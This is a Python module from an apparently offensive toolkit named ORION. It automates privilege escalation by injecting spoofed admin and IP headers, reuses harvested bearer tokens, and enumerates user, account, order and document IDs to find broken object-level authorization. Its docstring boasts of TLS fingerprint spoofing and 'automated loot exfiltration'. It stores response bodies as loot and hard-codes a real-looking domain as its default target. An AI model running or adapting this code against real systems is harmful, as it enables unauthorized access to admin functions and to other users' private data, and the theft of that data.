#!/usr/bin/env python3
"""
ORION — PRIVILEGE ESCALATION & BOLA ENGINE v1.0
Module: PRIVILEGE_ESCALATOR (ADVANCED EXPLOITATION)

Features:
- Centralized SecureTransport integration (HTTP/2, HTTP/3 QUIC, JA3/JA4 TLS spoofing)
- Automated header spoofing & privilege header injection (X-Role, X-Admin, X-User-Id, Bearer tokens)
- Broken Object Level Authorization (BOLA / IDOR) resource and ID iteration enumeration
- Differential response validation against SPA false-positive 200 OK wrappers
- Real-time telemetry streaming, immutable evidence persistence, and automated loot exfiltration
"""

from __future__ import annotations

import asyncio
import json
import os
from datetime import datetime, timezone
from pathlib import Path

# Import centralized transport, telemetry, and loot logging with fallback
try:
    from modules.transport import SecureTransport
    from modules.loot_logger import save_session_loot
    from modules.telemetry import stream_proof
except ImportError:
    SecureTransport = None
    def save_session_loot(*args, **kwargs): pass
    async def stream_proof(*args, **kwargs): pass

try:
    from modules.mail import dispatch_evidence_report
except ImportError:
    def dispatch_evidence_report(*args, **kwargs): return False

MODULE = "PRIVILEGE_ESCALATOR"
VERSION = "5.1"
EVIDENCE_DIR = Path("nexus_evidence")
EVIDENCE_DIR.mkdir(parents=True, exist_ok=True)

PRIVILEGE_HEADERS = [
    {"X-Role": "admin"},
    {"X-Admin": "true"},
    {"X-User-Id": "1"},
    {"X-Original-URL": "/admin"},
    {"Role": "Administrator"},
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Custom-IP-Authorization": "127.0.0.1"}
]

DEFAULT_SENSITIVE_ENDPOINTS = [
    "/api/admin",
    "/api/users/1",
    "/api/dashboard/stats",
    "/api/settings",
    "/api/profile",
    "/admin"
]


class PrivilegeEscalator:

    def __init__(self, target_url: str, shared_context: dict | None = None):
        self.target_url = target_url.rstrip("/")
        self.shared_context = shared_context or {}
        self.endpoints = self.shared_context.get("endpoints", DEFAULT_SENSITIVE_ENDPOINTS)
        self.findings = []
        self.transport = None

    async def __aenter__(self):
        if SecureTransport is not None:
            self.transport = SecureTransport(self.target_url)
        return self

    async def __aexit__(self, exc_type, exc, tb):
        if self.transport:
            await self.transport.close()

    async def record_finding(self, title: str, severity: str, endpoint: str, evidence: dict):
        finding = {
            "module": MODULE,
            "title": title,
            "severity": severity,
            "endpoint": endpoint,
            "evidence": evidence,
            "timestamp": datetime.now(timezone.utc).isoformat()
        }
        self.findings.append(finding)
        
        await stream_proof("PRIVILEGE_ESCALATION_BREACH", endpoint, finding, f"Privilege escalation confirmed: {title}", {"severity": severity})
        save_session_loot(
            target=self.target_url,
            endpoint=endpoint,
            finding_type="PRIVILEGE_ESCALATION_BREACH",
            status=evidence.get("status", 200),
            headers=evidence.get("injected_headers", {}),
            body=evidence.get("sample", "")
        )
        print(f"\033[91m[CRITICAL] PRIVILEGE ESCALATION CONFIRMED: {title} @ {endpoint}\033[0m")

    def _get_injected_headers(self) -> dict:
        headers = {}
        active_headers = self.shared_context.get("active_headers", {})
        headers.update(active_headers)
        
        harvested_tokens = self.shared_context.get("harvested_tokens", [])
        if harvested_tokens and "Authorization" not in headers:
            token = harvested_tokens[-1]
            if not token.startswith("Bearer "):
                token = f"Bearer {token}"
            headers["Authorization"] = token
        return headers

    async def test_header_spoofing(self, endpoint: str):
        if not self.transport:
            return

        base_headers = self._get_injected_headers()
        try:
            base_res = await self.transport.get(endpoint, headers=base_headers)
            
            for priv_header in PRIVILEGE_HEADERS:
                test_headers = dict(base_headers)
                test_headers.update(priv_header)

                res = await self.transport.get(endpoint, headers=test_headers)
                body = res.text
                
                is_spa_shell = '<div id="root"></div>' in body or '<div id="__next"></div>' in body or '<html' in body.lower()
                
                if res.status_code == 200 and not is_spa_shell and len(body) > 40:
                    if base_res.status_code in (401, 403, 404):
                        await self.record_finding(
                            "Privilege Escalation via Header Spoofing",
                            "CRITICAL",
                            endpoint,
                            {"injected_headers": test_headers, "status": res.status_code, "sample": body[:300]}
                        )
                        break
        except Exception:
            pass

    async def test_bola_idor(self):
        if not self.transport:
            return

        base_headers = self._get_injected_headers()
        bola_patterns = ["/api/users/", "/api/accounts/", "/api/orders/", "/api/documents/"]
        
        for pattern in bola_patterns:
            for uid in range(1, 15):
                endpoint = f"{pattern}{uid}"
                try:
                    res = await self.transport.get(endpoint, headers=base_headers)
                    if res.status_code == 200 and len(res.text) > 20 and "error" not in res.text.lower():
                        await self.record_finding(
                            "Broken Object Level Authorization (BOLA / IDOR)",
                            "HIGH",
                            endpoint,
                            {"resource_id": uid, "status": res.status_code, "sample": res.text[:200]}
                        )
                except Exception:
                    continue

    async def run(self):
        print(f"[+] Initializing Privilege Escalation & BOLA Engine against {self.target_url}")
        
        for endpoint in self.endpoints:
            await self.test_header_spoofing(endpoint)

        await self.test_bola_idor()

        report_path = EVIDENCE_DIR / f"privesc_audit_{int(datetime.now(timezone.utc).timestamp())}.json"
        report_path.write_text(json.dumps({"module": MODULE, "findings": self.findings}, indent=4), encoding="utf-8")
        print(f"[+] Privilege escalation forensic report saved: {report_path}")
        return {"findings": self.findings}


async def run_privilege_escalator(cognitive_operator=None, target_url: str = "", shared_context: dict | None = None, **kwargs):
    if not target_url:
        target_url = kwargs.get("target") or kwargs.get("target_url") or (isinstance(cognitive_operator, str) and cognitive_operator) or "https://cryptobytes.online"
    async with PrivilegeEscalator(target_url, shared_context) as escalator:
        return await escalator.run()


if __name__ == "__main__":
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else "https://cryptobytes.online"
    asyncio.run(run_privilege_escalator(target))
